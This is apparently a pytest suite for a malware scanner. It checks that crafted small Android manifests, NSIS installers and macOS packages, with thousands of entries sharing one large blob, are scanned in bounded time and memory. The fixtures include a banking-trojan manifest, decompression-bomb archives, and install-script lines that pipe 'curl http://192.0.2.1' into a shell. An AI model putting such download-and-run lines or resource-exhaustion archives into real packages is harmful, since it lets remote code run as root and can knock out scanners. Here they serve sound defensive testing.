"""Small files that would take hours, or all memory, because thousands of entries in them share one large piece of data.

Tables in files say where something is: a name, a section, the contents of a file. Nothing keeps a thousand rows from
naming the same megabyte, so what is read for each row has to be limited for all rows together, or read only once.
Every test here has a file of that kind, which has to be done with in seconds, and in which nothing may be missed.
"""
import random
import struct
import time
import tracemalloc
import zlib
from contextlib import contextmanager

import pytest

from samples import EICAR, benign_pe, bound, build_apk, build_axml, build_cpio, build_nsis, manifest
from zscan import apk, macpkg, nsis
from zscan.archives import Budget, Limits, iter_members
from zscan.scanner import Scanner


@pytest.fixture(scope="module")
def scanner():
    return Scanner()


@contextmanager
def within(seconds: float = 3, megabytes: int = 0):
    """What is done here may take this much processor time, and use this much memory more than before."""
    if megabytes:
        tracemalloc.start()
    begun = time.process_time()
    try:
        yield
        took = time.process_time() - begun
        used = tracemalloc.get_traced_memory()[1] >> 20 if megabytes else 0
    finally:
        tracemalloc.stop()
    assert took < seconds
    assert used <= megabytes


def titles(report) -> set:
    return {f.title for r in report.iter_tree() for f in r.findings}


def noise(size: int) -> bytes:
    return random.Random(size).randbytes(size)


# ---------------------------------------------------------------- Android apps

TROJAN = manifest("com.example.bank", ["RECEIVE_SMS", "SYSTEM_ALERT_WINDOW", "REQUEST_INSTALL_PACKAGES"],
                  [bound("service", "BIND_ACCESSIBILITY_SERVICE", "android.accessibilityservice.AccessibilityService")],
                  launcher=False)
BANKING = "Hides its icon and has the abilities Android banking trojans use"
START, END = 0x0102, 0x0103


def axml_chunks(axml: bytes) -> list:
    out, at = [], 8
    while at < len(axml):
        size, = struct.unpack_from("<I", axml, at + 4)
        out.append(axml[at:at + size])
        at += size
    return out


def axml_of(chunks) -> bytes:
    body = b"".join(chunks)
    return struct.pack("<HHI", 3, 8, 8 + len(body)) + body


def pool_with(pool: bytes, text: str, offsets) -> bytes:
    """A string pool with one long text more, and as many entries as there are offsets into it (in characters)."""
    count, _styles, _flags, start, _ = struct.unpack_from("<5I", pool, 8)
    places, strings = pool[28:28 + 4 * count], pool[start:]
    long = text.encode("utf-16-le")
    places += b"".join(struct.pack("<I", len(strings) + 2 * at) for at in offsets)
    strings += struct.pack("<HH", len(text) >> 16 | 0x8000, len(text) & 0xFFFF) + long + b"\0\0"
    count = len(places) // 4
    header = struct.pack("<5I", count, 0, 0, 28 + len(places), 0)
    return struct.pack("<HHI", 1, 28, 28 + len(places) + len(strings)) + header + places + strings


def test_entries_of_a_manifest_that_share_one_long_string(scanner, tmp_path):
    pool, *rest = axml_chunks(build_axml(TROJAN))
    axml = axml_of([pool_with(pool, "a" * 500_000, [0] * 3000), *rest])
    f = tmp_path / "a.apk"
    f.write_bytes(build_apk(axml))
    assert f.stat().st_size < 10_000
    with within(20, megabytes=100):
        assert BANKING in titles(scanner.scan_file(f))


def element(values, step: int = 20, count: int = 0) -> bytes:
    """An element with attributes that have these strings (by their numbers), or that says that it has more."""
    attributes = b"".join(struct.pack("<IIIHBBI", 0xFFFFFFFF, n, n, 8, 0, 3, n) for n in values)
    ext = struct.pack("<IIHHHHHH", 0xFFFFFFFF, 0, 20, step, count or len(values), 0, 0, 0)
    return (struct.pack("<HHIII", START, 16, 36 + len(attributes), 1, 0xFFFFFFFF) + ext + attributes
            + struct.pack("<HHIIIII", END, 16, 24, 1, 0xFFFFFFFF, 0xFFFFFFFF, 0))


def test_strings_of_a_manifest_that_overlap():
    """The text is made of a character that also says how long a string is, so that one starts at each."""
    pool, *rest = axml_chunks(build_axml(TROJAN))
    first, = struct.unpack_from("<I", pool, 8)
    more = [element([first + n]) for n in range(20_000)]
    axml = axml_of([pool_with(pool, "\u7fff" * 60_000, range(20_000)), *rest[:-2], *more, *rest[-2:]])
    with within(10, megabytes=100):
        assert "sms_read" in apk.read_app(apk.parse_axml(axml)[0]).abilities


def test_attributes_that_overlap():
    """An element says how far apart its attributes are: if it is one byte, there can be as many as there are bytes."""
    chunks = axml_chunks(build_axml(TROJAN))
    axml = axml_of([*chunks[:-2], *[element([1] * 3200, step=1, count=63_000)] * 60, *chunks[-2:]])
    with within(3):
        root, odd = apk.parse_axml(axml)
    assert "sms_read" in apk.read_app(root).abilities
    assert odd == ["more than 200000 attributes; the rest not read"]


@pytest.mark.parametrize("name", ["service", "intent-filter", "other"])
def test_elements_in_elements(name):
    chunks = axml_chunks(build_axml(TROJAN))
    kinds = [struct.unpack_from("<H", c)[0] for c in chunks]
    # They start in this order: manifest, three permissions, application, service, intent-filter, action.
    n = {"service": 5, "intent-filter": 6, "other": 1}[name]
    start = [c for c, kind in zip(chunks, kinds) if kind == START][n]
    end = chunks[kinds.index(END)]
    with within(3):
        root, odd = apk.parse_axml(axml_of([*chunks[:-2], *[start] * 20_000, *[end] * 20_000, *chunks[-2:]]))
        assert odd == [] and apk.read_app(root).abilities == {"accessibility", "sms_read", "overlay", "install", "hidden"}


# ---------------------------------------------------------------- installers

def nsis_members(overlay: bytes) -> list:
    data = benign_pe() + overlay
    return list(iter_members(data, "nsis", Budget(Limits())))


@pytest.mark.parametrize("method", ["zlib", "lzma"])
def test_many_small_blocks_in_front_of_a_big_one(method):
    files = {f"{n}.txt": b"%d" % n for n in range(5000)}
    data = build_nsis({"$INSTDIR": {**files, "eicar.com": EICAR, "noise.bin": noise(12 << 20)}}, method, solid=True)
    with within(6):
        members = nsis_members(data)
    assert [m.data for m in members] == [*files.values(), EICAR, noise(12 << 20)]


def nsis_with_header(header: bytes, blocks: bytes) -> bytes:
    def packed(raw):
        c = zlib.compressobj(9, zlib.DEFLATED, -15)
        raw = c.compress(raw) + c.flush()
        return struct.pack("<I", len(raw) | 0x80000000) + raw
    body = packed(header) + blocks
    return struct.pack("<I", 0) + b"\xef\xbe\xad\xdeNullsoftInst" + struct.pack("<II", len(header), 28 + len(body)) + body


def nsis_header(entries, strings: bytes) -> bytes:
    table = b"".join(struct.pack("<7i", *e) for e in entries)
    where = [(0, 0), (0, 0), (68, len(entries)), (68 + len(table), 0), *[(0, 0)] * 4]
    return struct.pack("<I", 0) + b"".join(struct.pack("<II", *w) for w in where) + table + strings


@pytest.mark.parametrize("wide", [False, True])
def test_files_of_an_installer_with_the_same_long_name(wide):
    name = ("a" * 200_000 + "\0").encode("utf-16-le" if wide else "latin-1")
    entries = [(20, 0, 1 + n, 100 + n, 0, 0, 0) for n in range(3000)]
    entries += [(20, 0, 1 + 200_001, 0, 0, 0, 0)]
    header = nsis_header(entries, (b"\0\0" if wide else b"\0") + name + "b.exe\0".encode("utf-16-le" if wide else "latin-1"))
    with within(3):
        members = nsis_members(nsis_with_header(header, struct.pack("<I", len(EICAR)) + EICAR))
    assert [(m.name, m.data) for m in members] == [("b.exe", EICAR)]


def test_very_many_blocks_that_are_too_large():
    c = zlib.compressobj(9, zlib.DEFLATED, -15)
    big = c.compress(bytes(70 << 20)) + c.flush()
    block = struct.pack("<I", len(big) | 0x80000000) + big
    with within(5):
        members = nsis_members(nsis_with_header(nsis_header([], b"\0\0"), block * 400 + struct.pack("<I", 68) + EICAR))
    assert members[0].note == "larger than allowed"
    assert "more than 512 MiB" in members[-1].note


# ---------------------------------------------------------------- Mac packages

def xar(toc: str, heap: bytes = b"") -> bytes:
    """A xar archive with this table of contents."""
    raw = f"<xar><toc>{toc}</toc></xar>".encode()
    packed = zlib.compress(raw)
    return struct.pack(">4sHHQQI", b"xar!", 28, 1, len(packed), len(raw), 0) + packed + heap


def xar_file(name: str, inside: str = "", kind: str = "", size: int = -1, style: str = "application/octet-stream") -> str:
    """One entry. All with a size have the same data, from the start of the heap."""
    data = f'<data><offset>0</offset><length>{size}</length><size>{size}</size><encoding style="{style}"/></data>'
    return (f"<file><name>{name}</name><type>{kind or ('directory' if inside else 'file')}</type>"
            f"{data if size >= 0 else ''}{inside}</file>")


def test_files_in_a_folder_with_a_long_name():
    files = "".join(xar_file(f"{n}.txt") for n in range(3000)) + xar_file("eicar.com", size=len(EICAR))
    data = xar(xar_file("a" * 1_000_000, xar_file("b", files)), EICAR)
    with within(5, megabytes=200):
        members = list(iter_members(data, "xar", Budget(Limits())))
    assert len(members) == 3001 and members[-1].data == EICAR
    assert members[-1].name.endswith("/b/eicar.com") and members[0].name.startswith("aaa")


def test_files_that_all_have_the_same_data():
    size = 24 << 20
    data = xar("".join(xar_file(f"{n}.bin", size=size) for n in range(3000)), noise(size))
    with within(4):
        members = list(iter_members(data, "xar", Budget(Limits())))
    assert sum(m.data is not None for m in members) == 10           # what 256 MB have room for
    assert members[10].note and members[-1].note


def test_files_that_all_unpack_to_too_much():
    packed = zlib.compress(bytes(70 << 20), 9)
    data = xar("".join(xar_file(f"{n}.bin", size=len(packed), style="application/x-gzip") for n in range(3000)), packed)
    with within(6):
        members = list(iter_members(data, "xar", Budget(Limits())))
    assert "larger than 64 MiB" in members[0].note
    assert members[-1].note == "reading on would mean unpacking more than 512 MiB"


def test_a_payload_in_chunks_of_one_byte():
    inside = build_cpio([("a.txt", b"a" * 300_000), ("eicar.com", EICAR)])
    chunks = b"".join(struct.pack(">QQ", 1 << 24, 1) + inside[n:n + 1] for n in range(len(inside)))
    data = xar(xar_file("Payload", size=12 + len(chunks)), b"pbzx" + struct.pack(">Q", 1 << 24) + chunks)
    with within(4):
        members = list(iter_members(data, "xar", Budget(Limits())))
    assert [(m.name, m.data) for m in members] == [("Payload/a.txt", b"a" * 300_000), ("Payload/eicar.com", EICAR)]


PLIST = b"<installer-gui-script><script>system.run('/bin/sh', '-c', 'curl http://192.0.2.1')</script></installer-gui-script>"


@pytest.mark.parametrize("name", ["Distribution", "PackageInfo"])
def test_very_many_lists_of_what_a_package_does(name):
    text = PLIST + b" " * 3_000_000
    packed = zlib.compress(text, 9)
    entries = "".join(xar_file(f"{n}.pkg", xar_file(name, size=len(packed), style="application/x-gzip")) for n in range(400))
    first = xar_file("Distribution", size=len(packed), style="application/x-gzip")
    with within(6, megabytes=100):
        found = macpkg.package_findings(xar(first + entries, packed))
    assert "Installer JavaScript runs programs when the package is opened" in {f.title for f in found}


def test_very_many_folders_with_the_same_scripts():
    scripts = build_cpio([(f"{n}", b"") for n in range(900)] + [("postinstall", b"curl http://192.0.2.1 | sh\n")])
    entries = "".join(xar_file(f"{n}.pkg", xar_file("Scripts", size=len(scripts))) for n in range(1500))
    data = xar(entries + xar_file("PackageInfo", size=1), scripts)
    with within(5, megabytes=100):
        found = macpkg.package_findings(data)
    assert "Install script downloads and runs code as root" in {f.title for f in found}
